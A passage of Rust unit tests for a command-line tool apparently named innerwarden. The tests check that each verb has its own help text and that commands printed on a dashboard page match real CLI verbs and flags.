    /// An Active Defence verb must NOT be answered here: it has to reach the
    /// host layer, or the upsell, exactly as before.
    #[test]
    fn a_host_verb_is_not_answered_by_this_binary() {
        for verb in ["get", "exec-gate"] {
            assert!(crate::upsell::is_host_command(verb));
            assert!(
                for_invocation(verb, &args(&["--help"])).is_none(),
                "`{verb} --help` belongs to the host layer"
            );
        }
    }

    /// Every usage names ITS OWN verb on the first line, and carries the footer.
    ///
    /// The first-line rule is what stops the top-level help from counting as an
    /// answer: `install --help` and `uninstall --help` used to print it, which
    /// looks handled and says nothing about the verb you asked about. The footer
    /// is what stops a command's NORMAL output from counting: `llm --help` used
    /// to print `innerwarden llm - not configured ...`, which also starts with
    /// the verb's own name.
    #[test]
    fn every_usage_is_a_synopsis_of_its_own_verb() {
        let p = prog();
        for verb in NATIVE_VERBS {
            let text = usage(verb, &[]).unwrap_or_else(|| panic!("`{verb}` has no usage"));
            let first = text.lines().next().unwrap_or_default();
            assert!(
                first.starts_with(&format!("{p} {verb}")),
                "`{verb}` usage must open with `{p} {verb}`, got: {first}"
            );
            assert!(
                text.contains(&footer(&p)),
                "`{verb}` usage must carry the footer"
            );
        }
    }

    /// The list above must not drift away from what the binary actually offers:
    /// every verb the top-level help advertises, and that this binary answers
    /// itself, must have a usage of its own.
    #[test]
    fn every_verb_the_top_level_help_lists_has_its_own_usage() {
        let p = prog();
        let prefix = format!("{p} ");
        for line in crate::help_text().lines() {
            let Some(tail) = line.trim_start().strip_prefix(&prefix) else {
                continue;
            };
            let verb = tail.split_whitespace().next().unwrap_or_default();
            // The banner (`innerwarden 1.3.7 - ...`) and the `--version` line
            // are not verbs, and an Active Defence verb is not answered here.
            let looks_like_a_verb = !verb.is_empty()
                && verb.chars().all(|c| c.is_ascii_lowercase() || c == '-')
                && !verb.starts_with('-');
            if !looks_like_a_verb || crate::upsell::is_host_command(verb) {
                continue;
            }
            assert!(
                usage(verb, &[]).is_some(),
                "`{verb}` is advertised in --help but has no usage of its own"
            );
        }
    }

    /// The commands the dashboard prints with no per-agent argument
    /// (`FIXED_COMMANDS` in the Community pages' `words.ts`), read out of the
    /// list one quoted command per line.
    fn dashboard_fixed_commands() -> Vec<String> {
        let words = include_str!("../../dashboard-kit/web/src/community/words.ts");
        let start = words
            .find("export const FIXED_COMMANDS = [")
            .expect("words.ts names FIXED_COMMANDS");
        let body = &words[start..];
        let end = body.find("] as const;").expect("FIXED_COMMANDS ends");
        body[..end]
            .lines()
            .skip(1)
            .filter_map(|line| {
                let line = line.trim().trim_end_matches(',');
                line.strip_prefix('"')
                    .and_then(|rest| rest.strip_suffix('"'))
                    .map(str::to_string)
            })
            .collect()
    }

    /// Every fixed command a dashboard page tells a person to type is one this
    /// binary answers: its verb is dispatched natively, and every subcommand
    /// and flag it carries is in that verb's own usage. A `<placeholder>` and
    /// the `--` before a wrapped command are the person's to fill in.
    ///
    /// FAILS ON REVERT: a misspelt verb or flag in `words.ts`
    /// (`innerwarden enforce --all`, `innerwarden agent connect`) has no usage
    /// that holds it.
    #[test]
    fn dashboard_fixed_commands_are_real_cli_verbs() {
        let commands = dashboard_fixed_commands();
        assert!(
            commands.len() >= 10,
            "the list was read, not skipped: {commands:?}"
        );
        for command in &commands {
            let mut words = command.split_whitespace();
            assert_eq!(words.next(), Some("innerwarden"), "{command}");
            let verb = words.next().unwrap_or_else(|| panic!("{command}: no verb"));
            assert!(
                NATIVE_VERBS.contains(&verb),
                "{command}: `{verb}` is not a verb this binary dispatches"
            );
            let rest: Vec<String> = words.clone().map(str::to_string).collect();
            let text = usage(verb, &rest)
                .unwrap_or_else(|| panic!("{command}: `{verb}` has no usage of its own"));
            for word in words {
                if word == "--" || (word.starts_with('<') && word.ends_with('>')) {
                    continue;
                }
                assert!(
                    text.split(|c: char| c.is_whitespace() || "[]|".contains(c))
                        .any(|token| token == word),
                    "{command}: `{word}` is not in the usage of `{verb}`:\n{text}"
                );
            }
        }
    }
}
